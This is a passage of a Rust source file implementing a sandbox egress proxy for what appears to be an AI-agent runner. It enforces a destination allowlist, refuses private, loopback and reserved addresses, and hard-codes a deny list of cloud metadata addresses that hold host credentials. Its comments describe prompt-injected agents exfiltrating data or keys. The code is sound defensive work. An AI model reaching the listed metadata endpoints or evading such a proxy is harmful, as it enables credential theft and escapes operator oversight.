//! Egress proxy for the sandbox (ADR-0044, ADR-0119, threat model 7.1, 7.2 and R24).
//!
//! By default (ADR-0119; `run --open-network` turns it off on a Docker host) a sandbox has no
//! route to the network at all: it runs on an internal Docker network
//! ([`crate::docker::ensure_internal_network`]), and the only thing it can reach is this proxy
//! on the network's gateway address. The proxy lets a connection out only when its destination
//! is on the allowlist, so a prompt-injected agent cannot send what it read, or the key in its
//! environment, to a host of its choosing. `--egress-allow-public` admits every destination
//! whose addresses are public ([`Rule::any_public`]), for hosts that need the open internet.
//!
//! - `CONNECT host:port` (HTTPS, and anything else tunnelled) and plain `http://` requests in
//!   absolute form are served. Every other request is refused.
//! - The decision is made on the destination name the client asked for: the allowlist is
//!   the host-wide rules (`--egress-allow`, the package mirrors of `--sandbox-env`) plus the
//!   run's own (its model provider or gateway). Everything else is `403`.
//! - The proxy resolves the name itself and connects to an address that it checked, so a DNS
//!   answer cannot lead into the runner host's own network: loopback, link-local (cloud
//!   metadata), multicast and unspecified addresses are always refused, and private ones
//!   (RFC 1918, 100.64.0.0/10, fc00::/7) unless `--egress-allow-private` says that the
//!   allowed hosts are internal ones.
//! - Nothing is inspected or decrypted: a tunnel is bytes. The allowlist limits where data
//!   can go, not what it is (exfiltration to an allowed host stays possible).
//!
//! The proxy is in two halves. The front half serves the client's HTTP: the credential, the
//! `CONNECT` or the absolute `http://` request, the tunnel's bytes ([`FrontHalf`], [`serve`]).
//! The broker decides and connects ([`Connector`]): the destination's name, the allowlists,
//! the tunnel bound, the resolved addresses. On a host whose sandboxes use the bridge, the
//! front half runs in a confined front process (ADR-0112, path C, part 2) on the listener this
//! host bound, and asks for each destination over its wire; this process keeps the broker,
//! makes the connection and hands its descriptor over. Elsewhere both halves run here.
//!
//! Every run gets a listener of its own, on a port of the network's gateway address, which
//! stands for the run: its rules, its list of denied destinations (shown in the run's log,
//! so an operator sees what to allow) and its end, when the guard is dropped. The listener
//! asks for a credential of the run (`Proxy-Authorization: Basic`, in the proxy URL of the
//! sandbox's environment), so a sandbox cannot use the rules of another run, which may
//! include hosts that a member approved for that run only. The proxy refuses to connect to
//! its own address, so an allowed name that points at the runner host reaches none of the
//! host's listeners.
//!
//! A sandbox VM (crate::pool) gets its listener before any run claims it: the VM's own
//! settings name it when the VM is created. Such a listener ([`EgressProxy::start_slot`]) refuses every
//! destination, the host-wide ones included, until the run that claims the VM binds its rules
//! to it ([`EgressGuard::bind`]).

use std::collections::BTreeSet;
use std::convert::Infallible;
use std::net::{IpAddr, SocketAddr};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, RwLock};
use std::time::Duration;

use anyhow::{Context, Result};
use base64::Engine;
use base64::engine::general_purpose::STANDARD;
use http_body_util::combinators::UnsyncBoxBody;
use http_body_util::{BodyExt, Full};
use hyper::body::{Bytes, Incoming};
use hyper::header::{self, HeaderMap, HeaderName, HeaderValue};
use hyper::{Method, Request, Response, StatusCode};
use hyper_util::rt::{TokioIo, TokioTimer};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::Semaphore;
use tokio_util::sync::CancellationToken;
use uuid::Uuid;

use crate::front::sandbox::{SandboxFront, Serving};
use crate::git_proxy::{Endpoint, new_secret};
use crate::secret_eq::secret_eq;

/// Open connections per run; more wait until one closes.
const MAX_CONNECTIONS: usize = 256;
/// Open tunnels per run (each holds two sockets of the runner host).
const MAX_TUNNELS: usize = 256;
/// The user name of the proxy credential.
const PROXY_USER: &str = "tinfirm";
const HEADER_READ_TIMEOUT: Duration = Duration::from_secs(30);
const RESOLVE_TIMEOUT: Duration = Duration::from_secs(10);
const CONNECT_TIMEOUT: Duration = Duration::from_secs(15);
/// Until the upstream of a plain HTTP request answers with its headers.
const RESPONSE_TIMEOUT: Duration = Duration::from_secs(300);
/// Denied destinations remembered per run (for the run's log).
const MAX_DENIED_REMEMBERED: usize = 64;
/// The port of a rule without one: HTTPS.
const DEFAULT_PORT: u16 = 443;
/// Variables that point a sandbox at the proxy. `--sandbox-env` may not set them.
pub const PROXY_ENV: [&str; 8] = [
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "NO_PROXY",
    "ALL_PROXY",
    "http_proxy",
    "https_proxy",
    "no_proxy",
    "all_proxy",
];

type BoxError = Box<dyn std::error::Error + Send + Sync>;
type ProxyBody = UnsyncBoxBody<Bytes, BoxError>;

fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

// ----- the allowlist ---------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq)]
enum HostPattern {
    /// `registry.example.com`
    Exact(String),
    /// `*.example.com`: any subdomain, not `example.com` itself. Holds `example.com`.
    Subdomains(String),
    /// `192.0.2.10`, `[2001:db8::1]`
    Ip(IpAddr),
    /// `--egress-allow-public` (ADR-0119): any host, on any port, whose address is public. No
    /// entry of an allowlist parses to it; a destination that only it admits never reaches a
    /// private address, `--egress-allow-private` or not.
    Public,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Ports {
    One(u16),
    Any,
}

/// One allowlist entry: `HOST[:PORT]`. `HOST` is a name, `*.` and a name (the subdomains),
/// or an IP address. The port is 443 unless given; `:*` is every port.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Rule {
    host: HostPattern,
    ports: Ports,
}

impl Rule {
    /// Whether the rule names an IP address, not a host name.
    pub fn is_ip(&self) -> bool {
        matches!(self.host, HostPattern::Ip(_))
    }

    /// The rule of `--egress-allow-public` (ADR-0119): every host and port whose addresses are
    /// public. Loopback, link-local, the metadata services and private addresses (RFC 1918,
    /// 100.64.0.0/10, fc00::/7) stay refused for a destination that only this rule admits.
    pub fn any_public() -> Rule {
        Rule {
            host: HostPattern::Public,
            ports: Ports::Any,
        }
    }

    /// Whether this is the rule of `--egress-allow-public`.
    pub fn is_any_public(&self) -> bool {
        self.host == HostPattern::Public
    }

    /// `example.com` of the rule `*.example.com`; `None` for any other rule.
    pub fn wildcard_base(&self) -> Option<&str> {
        match &self.host {
            HostPattern::Subdomains(domain) => Some(domain),
            _ => None,
        }
    }

    pub fn parse(entry: &str) -> std::result::Result<Rule, String> {
        let entry = entry.trim();
        if entry.is_empty() {
            return Err("an allowlist entry is empty".into());
        }
        if entry.contains("://")
            || entry.contains(['/', '@', '?', '#'])
            || entry.chars().any(char::is_whitespace)
        {
            return Err(
                "an allowlist entry is HOST or HOST:PORT, without a scheme, a user or a path"
                    .into(),
            );
        }
        let (host, port) = split_port(entry)?;
        let ports = match port {
            None => Ports::One(DEFAULT_PORT),
            Some("*") => Ports::Any,
            Some(port) => match port.parse::<u16>() {
                Ok(port) if port != 0 => Ports::One(port),
                _ => return Err(format!("`{port}` is not a port (1 to 65535, or `*`)")),
            },
        };
        let host = if let Ok(ip) = host.parse::<IpAddr>() {
            HostPattern::Ip(ip.to_canonical())
        } else {
            let host = host.trim_end_matches('.').to_ascii_lowercase();
            if host == "*" {
                return Err("`*` allows every host, which is no allowlist".into());
            }
            if let Some(domain) = host.strip_prefix("*.") {
                if !domain.contains('.') {
                    return Err(format!(
                        "`{host}` would allow a whole top-level domain; name a domain below it"
                    ));
                }
                check_hostname(domain)?;
                HostPattern::Subdomains(domain.to_string())
            } else {
                check_hostname(&host)?;
                HostPattern::Exact(host)
            }
        };
        Ok(Rule { host, ports })
    }

    fn matches(&self, target: &Target) -> bool {
        let port_ok = match self.ports {
            Ports::Any => true,
            Ports::One(port) => port == target.port,
        };
        port_ok
            && match (&self.host, target.ip) {
                (HostPattern::Public, _) => true,
                (HostPattern::Ip(ip), Some(target_ip)) => *ip == target_ip,
                (HostPattern::Ip(_), None) | (_, Some(_)) => false,
                (HostPattern::Exact(name), None) => *name == target.host,
                (HostPattern::Subdomains(domain), None) => target
                    .host
                    .strip_suffix(domain.as_str())
                    .is_some_and(|rest| rest.ends_with('.') && rest.len() > 1),
            }
    }

    /// The rule for the origin of an `http(s)` URL (a mirror, a gateway); `None` for a URL
    /// that is no http(s) URL with a host.
    pub fn for_url(url: &str) -> Option<Rule> {
        let url = url::Url::parse(url.trim()).ok()?;
        if !matches!(url.scheme(), "http" | "https") {
            return None;
        }
        let host = match url.host()? {
            url::Host::Domain(domain) => HostPattern::Exact(domain.to_ascii_lowercase()),
            url::Host::Ipv4(ip) => HostPattern::Ip(IpAddr::V4(ip)),
            url::Host::Ipv6(ip) => HostPattern::Ip(IpAddr::V6(ip).to_canonical()),
        };
        Some(Rule {
            host,
            ports: Ports::One(url.port_or_known_default()?),
        })
    }
}

impl std::fmt::Display for Rule {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match &self.host {
            HostPattern::Exact(name) => write!(f, "{name}")?,
            HostPattern::Subdomains(domain) => write!(f, "*.{domain}")?,
            HostPattern::Ip(IpAddr::V4(ip)) => write!(f, "{ip}")?,
            HostPattern::Ip(IpAddr::V6(ip)) => write!(f, "[{ip}]")?,
            HostPattern::Public => write!(f, "<any public address>")?,
        }
        match self.ports {
            Ports::One(port) => write!(f, ":{port}"),
            Ports::Any => write!(f, ":*"),
        }
    }
}

/// `HOST` and the port part of `HOST[:PORT]`, with `[v6]` brackets removed.
fn split_port(entry: &str) -> std::result::Result<(&str, Option<&str>), String> {
    if let Some(rest) = entry.strip_prefix('[') {
        let (host, after) = rest
            .split_once(']')
            .ok_or_else(|| "a `[` without its `]`".to_string())?;
        return match after {
            "" => Ok((host, None)),
            _ => after
                .strip_prefix(':')
                .map(|port| (host, Some(port)))
                .ok_or_else(|| "only a `:PORT` may follow `]`".to_string()),
        };
    }
    match entry.rsplit_once(':') {
        None => Ok((entry, None)),
        // More than one colon: an IPv6 address without brackets, which has no port.
        Some((host, _)) if host.contains(':') => Ok((entry, None)),
        Some((host, port)) => Ok((host, Some(port))),
    }
}

fn check_hostname(host: &str) -> std::result::Result<(), String> {
    let valid = !host.is_empty()
        && host.len() <= 253
        && host.split('.').all(|label| {
            !label.is_empty()
                && label.len() <= 63
                && !label.starts_with('-')
                && !label.ends_with('-')
                && label
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        });
    if valid {
        Ok(())
    } else {
        Err(format!("`{host}` is not a host name"))
    }
}

/// Where a client wants to connect.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Target {
    /// Lowercase, without a trailing dot or brackets.
    host: String,
    /// The host when it is an IP address.
    ip: Option<IpAddr>,
    port: u16,
}

impl Target {
    fn new(host: &str, port: u16) -> Target {
        let host = host
            .trim_start_matches('[')
            .trim_end_matches(']')
            .trim_end_matches('.')
            .to_ascii_lowercase();
        let ip = host.parse::<IpAddr>().ok().map(|ip| ip.to_canonical());
        Target { host, ip, port }
    }

    fn from_authority(
        authority: &hyper::http::uri::Authority,
        default_port: Option<u16>,
    ) -> Option<Target> {
        let port = authority.port_u16().or(default_port)?;
        Some(Target::new(authority.host(), port))
    }

    fn label(&self) -> String {
        match self.ip {
            Some(IpAddr::V6(ip)) => format!("[{ip}]:{}", self.port),
            _ => format!("{}:{}", self.host, self.port),
        }
    }
}

/// The host-wide settings of the egress proxy.
#[derive(Debug, Clone, Default)]
pub struct EgressSettings {
    /// `--egress-allow`, the package mirrors of `--sandbox-env`, and with
    /// `--egress-allow-public` [`Rule::any_public`].
    pub allow: Vec<Rule>,
    /// `--egress-allow-private`: allowed hosts may have private addresses.
    pub allow_private: bool,
    /// Loopback addresses are allowed (the test executor only; never a command-line option).
    pub allow_loopback: bool,
}

impl EgressSettings {
    /// The settings of `run`'s options: `Ok(None)` with the egress proxy off (`--open-network`,
    /// ADR-0119). The allowlist is `--egress-allow`, the mirrors of `--sandbox-env` and, with
    /// `allow_public` (`--egress-allow-public`), [`Rule::any_public`]; a `--sandbox-env` that
    /// sets a proxy variable is refused, because it would send the tools around (or past) the
    /// proxy.
    pub fn from_options(
        enabled: bool,
        allow: &[String],
        allow_private: bool,
        allow_public: bool,
        sandbox_env: &[(String, String)],
    ) -> Result<Option<EgressSettings>> {
        let entries = || allow.iter().filter(|e| !e.trim().is_empty());
        if !enabled {
            anyhow::ensure!(
                entries().next().is_none() && !allow_private && !allow_public,
                "--egress-allow, --egress-allow-public and --egress-allow-private (for allowed hosts) need the egress proxy, which --open-network turns off"
            );
            return Ok(None);
        }
        for (key, _) in sandbox_env {
            anyhow::ensure!(
                !PROXY_ENV.contains(&key.as_str()),
                "--sandbox-env sets {key}, which the egress proxy sets for every sandbox; a host whose sandboxes must use a proxy of your own (a corporate proxy) needs --open-network"
            );
        }
        let mut rules = entries()
            .map(|entry| Rule::parse(entry).map_err(|e| anyhow::anyhow!("--egress-allow: {e}")))
            .collect::<Result<Vec<_>>>()?;
        rules.extend(rules_from_sandbox_env(sandbox_env));
        if allow_public {
            rules.push(Rule::any_public());
        }
        Ok(Some(EgressSettings {
            allow: rules,
            allow_private,
            allow_loopback: false,
        }))
    }
}

/// How the sandboxes reach the network (ADR-0119, amending ADR-0044), as `run` and `doctor`
/// read their options.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Network {
    /// The egress proxy is on: the default, and always with a VM per run. `false`: an open
    /// network (`--open-network`).
    pub proxy: bool,
    /// What the options call for a warning about, one line each.
    pub warnings: Vec<String>,
    /// What the options call for a note about, one line each.
    pub notes: Vec<String>,
}

/// The note for `--egress-proxy`, which is no longer needed (ADR-0119).
pub const EGRESS_PROXY_NO_EFFECT: &str = "--egress-proxy (TINFIRM_RUNNER_EGRESS_PROXY) has no effect: the egress proxy is on by default (ADR-0119), and --open-network turns it off; remove the option";

/// The warning for an explicit `TINFIRM_RUNNER_EGRESS_PROXY=0` (or `--egress-proxy=false`).
pub const EGRESS_PROXY_OFF: &str = "TINFIRM_RUNNER_EGRESS_PROXY=0 (or --egress-proxy=false) turns the egress proxy off as --open-network does: the sandboxes get an open network. Say so with --open-network (TINFIRM_RUNNER_OPEN_NETWORK=1); the old option goes in a later release";

/// What the sandboxes reach on an open network, for the warnings of `run` and `doctor`.
pub const OPEN_NETWORK_RISK: &str = "open network (--open-network): the sandboxes reach any host directly, the services of this machine and the cloud's metadata service among them, so a prompt-injected agent can send out what it reads (threat model R24). Drop 169.254.0.0/16 and 168.63.129.16 from the sandboxes' bridge in this machine's firewall, or leave the option off: the egress proxy is the default (ADR-0119)";

/// The network of `run`'s options: `--open-network` (`TINFIRM_RUNNER_OPEN_NETWORK`), the old
/// `--egress-proxy` (`egress_proxy`, `None` when not given), and whether the host has a VM per
/// run (`vm`), whose firewall lets nothing out, so that the egress proxy is always on there.
pub fn choose_network(open_network: bool, egress_proxy: Option<bool>, vm: bool) -> Result<Network> {
    anyhow::ensure!(
        !(vm && open_network),
        "--open-network is for the Docker executor: a VM per run (--executor vm) has a firewall that lets nothing out, and the egress proxy is always its way to the network"
    );
    anyhow::ensure!(
        !(open_network && egress_proxy == Some(true)),
        "--open-network and --egress-proxy (TINFIRM_RUNNER_EGRESS_PROXY) ask for opposite things: remove --egress-proxy, which has no effect now that the egress proxy is the default (ADR-0119)"
    );
    let mut network = Network {
        proxy: true,
        ..Network::default()
    };
    match egress_proxy {
        Some(true) => network.notes.push(EGRESS_PROXY_NO_EFFECT.to_string()),
        Some(false) if vm => network.warnings.push(
            "TINFIRM_RUNNER_EGRESS_PROXY=0 has no effect with --executor vm: the egress proxy is always on there; remove it".to_string(),
        ),
        Some(false) => {
            network.proxy = false;
            network.warnings.push(EGRESS_PROXY_OFF.to_string());
        }
        None => {}
    }
    if open_network {
        network.proxy = false;
    }
    Ok(network)
}

/// Whether `ip` is an address of this machine: one that a socket can be bound to.
pub(crate) fn is_local_address(ip: IpAddr) -> bool {
    std::net::UdpSocket::bind(SocketAddr::new(ip, 0)).is_ok()
}

/// Cloud metadata services outside the link-local range (which is refused as a whole): they
/// hold the host's credentials, so no allowlist entry and no `--egress-allow-private` opens them.
const METADATA_ADDRESSES: [&str; 3] = [
    // Alibaba Cloud (inside 100.64.0.0/10, which `--egress-allow-private` opens).
    "100.100.100.200",
    // Azure's wire server, a public address.
    "168.63.129.16",
    // AWS's IPv6 instance metadata (inside fc00::/7).
    "fd00:ec2::254",
];

/// Why a connection to `ip` is refused whatever the allowlist says, or `None`. The model proxy
/// applies the same check to its gateway ([`crate::model_proxy`]).
pub(crate) fn refused_address(ip: IpAddr, settings: &EgressSettings) -> Option<&'static str> {
    refused_address_with(ip, settings.allow_private, settings.allow_loopback)
}

/// [`refused_address`] for a destination that only [`Rule::any_public`] admits: a private
/// address is refused too, whatever `--egress-allow-private` says, and so is loopback.
fn refused_public_address(ip: IpAddr) -> Option<&'static str> {
    refused_address_with(ip, false, false)
}

fn refused_address_with(
    ip: IpAddr,
    allow_private: bool,
    allow_loopback: bool,
) -> Option<&'static str> {
    if METADATA_ADDRESSES
        .iter()
        .any(|m| m.parse::<IpAddr>().is_ok_and(|m| m == ip.to_canonical()))
    {
        return Some("cloud metadata");
    }
    match ip.to_canonical() {
        IpAddr::V4(ip) => {
            let o = ip.octets();
            if ip.is_unspecified() || o[0] == 0 {
                Some("unspecified")
            } else if ip.is_loopback() {
                (!allow_loopback).then_some("loopback")
            } else if ip.is_link_local() {
                Some("link-local (cloud metadata)")
            } else if ip.is_multicast() || ip.is_broadcast() {
                Some("multicast")
            } else if (o[0] == 192 && o[1] == 0 && (o[2] == 0 || o[2] == 2))
                || (o[0] == 198 && o[1] & 0xfe == 18)
                || (o[0] == 198 && o[1] == 51 && o[2] == 100)
                || (o[0] == 203 && o[1] == 0 && o[2] == 113)
                || (o[0] == 192 && o[1] == 88 && o[2] == 99)
                || o[0] >= 240
            {
                // IETF protocol assignments, the three documentation ranges, the 6to4 relay
                // anycast range, the benchmarking range and the reserved class E.
                Some("reserved")
            } else if ip.is_private() || (o[0] == 100 && o[1] & 0xc0 == 64) {
                (!allow_private).then_some("private")
            } else {
                None
            }
        }
        IpAddr::V6(ip) => {
            // 6to4 (2002::/16) and NAT64 (64:ff9b::/96) carry an IPv4 address: it is the
            // one that counts.
            let s = ip.segments();
            // The local-use NAT64 prefix (RFC 8215, 64:ff9b:1::/48) embeds an address at a length
            // that depends on the network: it is refused as a whole.
            if s[0] == 0x64 && s[1] == 0xff9b && s[2] == 1 {
                return Some("translated");
            }
            let embedded = if s[0] == 0x2002 {
                Some([(s[1] >> 8) as u8, s[1] as u8, (s[2] >> 8) as u8, s[2] as u8])
            } else if s[0] == 0x64 && s[1] == 0xff9b && s[2..6] == [0; 4] {
                Some([(s[6] >> 8) as u8, s[6] as u8, (s[7] >> 8) as u8, s[7] as u8])
            } else {
                None
            };
            if let Some(v4) = embedded {
                return refused_address_with(
                    IpAddr::V4(std::net::Ipv4Addr::from(v4)),
                    allow_private,
                    allow_loopback,
                )
                .or(Some("translated"));
            }
            if ip.is_unspecified() {
                Some("unspecified")
            } else if ip.is_loopback() {
                (!allow_loopback).then_some("loopback")
            } else if ip.segments()[0] & 0xffc0 == 0xfe80 {
                Some("link-local")
            } else if (ip.segments()[0] == 0x2001 && ip.segments()[1] == 0x0db8)
                || (ip.segments()[0] == 0x0100 && ip.segments()[1..4] == [0; 3])
                || (ip.segments()[0] == 0x2001 && ip.segments()[1] < 0x0200)
            {
                // Documentation (2001:db8::/32), the discard prefix (100::/64) and the IETF
                // protocol assignments (2001::/23: Teredo, benchmarking, ORCHID and others).
                Some("reserved")
            } else if ip.segments()[0] & 0xffc0 == 0xfec0 {
                // Deprecated site-local addresses behave like private ones.
                (!allow_private).then_some("private")
            } else if ip.is_multicast() {
                Some("multicast")
            } else if ip.segments()[0] & 0xfe00 == 0xfc00 {
                (!allow_private).then_some("private")
            } else {
                None
            }
        }
    }
}

/// Why the egress proxy cannot work when sandboxes reach the host's listeners as `sandbox_host`, or
/// `None`. With Docker Desktop (or any engine in a VM) that name is `host.docker.internal`, an
/// address outside the subnet of an internal network: no sandbox could reach the proxy, the git
/// proxy or the platform tools, and every run would fail at its first connection, with timeouts.
pub fn unsupported_sandbox_host(sandbox_host: &str) -> Option<String> {
    (sandbox_host == crate::git_proxy::HOST_DOCKER_INTERNAL).then(|| {
        format!(
            "the egress proxy, on by default, needs Docker Engine on Linux: here the sandboxes would reach this machine as {sandbox_host}, which an internal Docker network cannot route to (Docker Desktop, or an engine in a VM), so every run would fail at its first connection. Run the runner host on a Linux machine with Docker Engine, or start it with --open-network (TINFIRM_RUNNER_OPEN_NETWORK=1), which gives the sandboxes an open network (ADR-0119)"
        )
    })
}

/// The rules for the package mirrors and registries that `--sandbox-env` names
/// (`TINFIRM_SANDBOX_*`, ADR-0025): the sandbox is set up to use them, so it may reach them.
pub fn rules_from_sandbox_env(env: &[(String, String)]) -> Vec<Rule> {
    const URLS: [&str; 3] = [
        "TINFIRM_SANDBOX_MAVEN_MIRROR",
        "TINFIRM_SANDBOX_NPM_REGISTRY",
        "TINFIRM_SANDBOX_PIP_INDEX",
    ];
    let mut rules = Vec::new();
    for (key, value) in env {
        if URLS.contains(&key.as_str()) {
            rules.extend(Rule::for_url(value));
        } else if key == "TINFIRM_SANDBOX_REGISTRY_MIRRORS" {
            rules.extend(value.split(',').filter_map(Rule::for_url));
        }
    }
    rules.dedup();
    rules
}

// ----- the proxy -------------------------------------------------------------------------

/// The runner host's egress proxy: the settings, and where runs' listeners bind.
pub struct EgressProxy {
    settings: Arc<EgressSettings>,
    bind_ip: IpAddr,
    sandbox_host: String,
    extra_hosts: Vec<String>,
}

impl EgressProxy {
    /// The proxy's listeners bind the address of the git proxy's [`Endpoint`] (the network's
    /// gateway), on a port of their own, and sandboxes reach them by the same host name.
    pub fn new(settings: EgressSettings, endpoint: &Endpoint) -> EgressProxy {
        EgressProxy {
            settings: Arc::new(settings),
            bind_ip: endpoint.bind.ip(),
            sandbox_host: endpoint.sandbox_host.clone(),
            extra_hosts: endpoint.extra_hosts.clone(),
        }
    }

    /// Starts a run's listener: the host-wide rules and `run_rules` apply until the guard is
    /// dropped.
    pub async fn start_run(&self, run_id: Uuid, run_rules: Vec<Rule>) -> Result<EgressGuard> {
        self.start_run_at(run_id, run_rules, &Serving::Host).await
    }

    /// [`EgressProxy::start_run`] for a sandbox whose proxies `serving` serves: with the
    /// sandbox's front, this process only decides and connects.
    pub async fn start_run_at(
        &self,
        run_id: Uuid,
        run_rules: Vec<Rule>,
        serving: &Serving,
    ) -> Result<EgressGuard> {
        let guard = self.start_slot(serving).await?;
        guard.bind(run_id, run_rules);
        Ok(guard)
    }

    /// A listener of no run yet, for a sandbox VM that no run has claimed yet (crate::pool):
    /// it refuses every destination until [`EgressGuard::bind`].
    pub async fn start_slot(&self, serving: &Serving) -> Result<EgressGuard> {
        anyhow::ensure!(
            !self.bind_ip.is_unspecified(),
            "the egress proxy must listen on the sandbox network's gateway, not on every address; leave TINFIRM_RUNNER_GIT_PROXY_BIND to an address of that network"
        );
        let secret = new_secret()?;
        let front = serving.front().cloned();
        let (listener, port) = match serving.tunnel_port(crate::front::wire::Service::Egress) {
            Some(port) => (None, port),
            None => {
                let listener = TcpListener::bind(SocketAddr::new(self.bind_ip, 0))
                    .await
                    .with_context(|| {
                        format!("cannot listen on {} for the egress proxy", self.bind_ip)
                    })?;
                let port = listener.local_addr()?.port();
                (Some(listener), port)
            }
        };
        let state = Arc::new(RunState {
            binding: RwLock::new(None),
            settings: self.settings.clone(),
            bind_ip: self.bind_ip,
            expected_auth: basic_auth(&secret),
            tunnels: Arc::new(Semaphore::new(MAX_TUNNELS)),
            denied: Mutex::new(BTreeSet::new()),
            allowed_count: AtomicU64::new(0),
            denied_count: AtomicU64::new(0),
            shutdown: CancellationToken::new(),
        });
        let connector: Arc<dyn Connector> = Arc::new(Direct(state.clone()));
        match &front {
            None => {
                let half = FrontHalf::new(
                    state.expected_auth.clone(),
                    connector,
                    state.shutdown.clone(),
                );
                let listener = listener.context("a listener in this process")?;
                tokio::spawn(serve(
                    crate::front::conn::Acceptor::listener(listener, false),
                    half,
                ));
            }
            Some(front) => {
                front
                    .listen_egress(listener, state.expected_auth.clone(), connector)
                    .await
                    .context("the sandbox's front cannot serve the egress proxy")?;
            }
        }
        let sandbox_host = serving
            .sandbox_host()
            .unwrap_or_else(|| self.sandbox_host.clone());
        let host = match sandbox_host.parse::<IpAddr>() {
            Ok(IpAddr::V6(ip)) => format!("[{ip}]"),
            _ => sandbox_host.clone(),
        };
        tracing::debug!(port, "egress proxy listening for a sandbox");
        Ok(EgressGuard {
            state,
            host,
            secret,
            sandbox_host,
            port,
            extra_hosts: self.extra_hosts.clone(),
            front,
        })
    }
}

/// A run's listener. Dropping it stops the listener and ends the run's open tunnels.
pub struct EgressGuard {
    state: Arc<RunState>,
    host: String,
    secret: String,
    sandbox_host: String,
    port: u16,
    extra_hosts: Vec<String>,
    /// The sandbox's front, when it serves the listener's HTTP.
    front: Option<Arc<SandboxFront>>,
}

impl EgressGuard {
    /// The run whose sandbox this listener serves: from now on the host-wide rules and
    /// `run_rules` apply. A listener is bound once; a second bind changes nothing.
    pub fn bind(&self, run_id: Uuid, run_rules: Vec<Rule>) {
        let mut binding = self
            .state
            .binding
            .write()
            .unwrap_or_else(|e| e.into_inner());
        if binding.is_some() {
            tracing::warn!(%run_id, "the egress proxy's listener serves a run already");
            return;
        }
        *binding = Some(Binding {
            run_id,
            rules: run_rules,
        });
        tracing::info!(%run_id, port = self.port, "egress proxy listening for a run");
    }

    /// The proxy's URL for the sandbox, with the run's credential. It contains a secret:
    /// never log it.
    pub fn url(&self) -> String {
        format!(
            "http://{PROXY_USER}:{}@{}:{}",
            self.secret, self.host, self.port
        )
    }

    /// The run's proxy secret, for the redactor.
    pub fn secret(&self) -> &str {
        &self.secret
    }

    /// The listener's address on this host, which a sandbox's tunnel reaches.
    pub fn local_addr(&self) -> SocketAddr {
        SocketAddr::new(self.state.bind_ip, self.port)
    }

    /// The `Proxy-Authorization` header value that the listener accepts.
    pub fn proxy_authorization(&self) -> &str {
        &self.state.expected_auth
    }

    /// Docker `extra_hosts` entries the sandbox needs to resolve the proxy's host name.
    pub fn extra_hosts(&self) -> &[String] {
        &self.extra_hosts
    }

    /// The variables that point the sandbox's tools at the proxy. The sandbox's own
    /// listeners (the git proxy and the platform endpoint, on the same host) stay direct.
    pub fn env(&self) -> Vec<(String, String)> {
        let url = self.url();
        let no_proxy = format!("localhost,127.0.0.1,::1,{}", self.sandbox_host);
        let mut env = Vec::new();
        for key in ["HTTP_PROXY", "http_proxy", "HTTPS_PROXY", "https_proxy"] {
            env.push((key.to_string(), url.clone()));
        }
        for key in ["NO_PROXY", "no_proxy"] {
            env.push((key.to_string(), no_proxy.clone()));
        }
        env.push(("JAVA_TOOL_OPTIONS".to_string(), self.java_options()));
        env
    }

    /// The JVM (Maven, Gradle) ignores the variables above. Basic authentication of a
    /// `CONNECT` is off in the JVM unless its disabled schemes are emptied.
    pub fn java_options(&self) -> String {
        let (host, port, user, pass) = (&self.host, self.port, PROXY_USER, &self.secret);
        format!(
            "-Dhttp.proxyHost={host} -Dhttp.proxyPort={port} -Dhttps.proxyHost={host} \
             -Dhttps.proxyPort={port} -Dhttp.proxyUser={user} -Dhttp.proxyPassword={pass} \
             -Dhttps.proxyUser={user} -Dhttps.proxyPassword={pass} \
             -Djdk.http.auth.tunneling.disabledSchemes= \
             -Dhttp.nonProxyHosts=localhost|127.*|[::1]|{}",
            self.sandbox_host
        )
    }

    /// The destinations this run asked for and was refused, as `host:port`, sorted.
    pub fn denied(&self) -> Vec<String> {
        lock(&self.state.denied).iter().cloned().collect()
    }

    /// The front process that serves this listener, when one does.
    pub fn front(&self) -> Option<&crate::front::handle::FrontHandle> {
        self.front.as_deref().map(SandboxFront::handle)
    }

    /// The run's places in use, of its 256 open connections.
    pub fn open_connections(&self) -> usize {
        MAX_TUNNELS - self.state.tunnels.available_permits()
    }

    /// Connections let through and refused so far.
    pub fn counts(&self) -> (u64, u64) {
        (
            self.state.allowed_count.load(Ordering::Relaxed),
            self.state.denied_count.load(Ordering::Relaxed),
        )
    }
}

impl Drop for EgressGuard {
    fn drop(&mut self) {
        self.state.shutdown.cancel();
        // The front closes the listener; it ends with its sandbox's last owner.
        if let Some(front) = self.front.take() {
            front.unlisten(crate::front::wire::Service::Egress);
        }
        tracing::info!(run_id = %self.state.run_label(), "egress proxy stopped for a run");
    }
}

impl std::fmt::Debug for EgressGuard {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("EgressGuard")
            .field("port", &self.port)
            .finish()
    }
}

/// The run a listener serves, and its own rules.
struct Binding {
    run_id: Uuid,
    rules: Vec<Rule>,
}

struct RunState {
    /// `None` until a run binds the listener ([`EgressGuard::bind`]): every destination is
    /// refused then.
    binding: RwLock<Option<Binding>>,
    settings: Arc<EgressSettings>,
    /// The listener's own address: never a destination.
    bind_ip: IpAddr,
    /// The `Proxy-Authorization` value of the run.
    expected_auth: String,
    /// Bounds the open tunnels; a tunnel holds its permit until it ends.
    tunnels: Arc<Semaphore>,
    denied: Mutex<BTreeSet<String>>,
    allowed_count: AtomicU64,
    denied_count: AtomicU64,
    shutdown: CancellationToken,
}

/// How a destination is on a run's allowlists.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Admitted {
    /// An entry that names it (a host, a domain's subdomains, an address).
    ByEntry,
    /// Only [`Rule::any_public`] (`--egress-allow-public`): its addresses must be public.
    AsPublic,
}

impl RunState {
    /// Whether the run's rules admit `target`, and how; `None`: they do not.
    fn allows(&self, target: &Target) -> Option<Admitted> {
        let binding = self.binding.read().unwrap_or_else(|e| e.into_inner());
        let binding = binding.as_ref()?;
        let mut admitted = None;
        for rule in self.settings.allow.iter().chain(&binding.rules) {
            if !rule.matches(target) {
